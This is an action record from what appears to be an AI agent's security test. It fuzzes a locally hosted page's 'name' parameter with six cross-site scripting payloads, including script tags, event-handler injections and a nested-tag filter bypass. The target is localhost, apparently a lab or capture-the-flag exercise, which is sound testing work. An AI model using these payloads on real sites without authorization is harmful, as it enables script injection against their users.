# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"keyword":"XSS","max-requests":6,"url":"http://127.0.0.1:32810/page?name={{params(payload)}}","variables":{"payload":["\u003cscript\u003ealert('XSS')\u003c/script\u003e","\u003cScRiPt\u003ealert('XSS')\u003c/ScRiPt\u003e","\u003cimg src=x onerror=alert('XSS')\u003e","\u003csvg onload=alert('XSS')\u003e","\u003cbody onload=alert('XSS')\u003e","\u003cscr\u003cscript\u003eipt\u003ealert('XSS')\u003c/scr\u003c/script\u003eipt\u003e"]}},"identifier":"xss_payload_probe"}
```

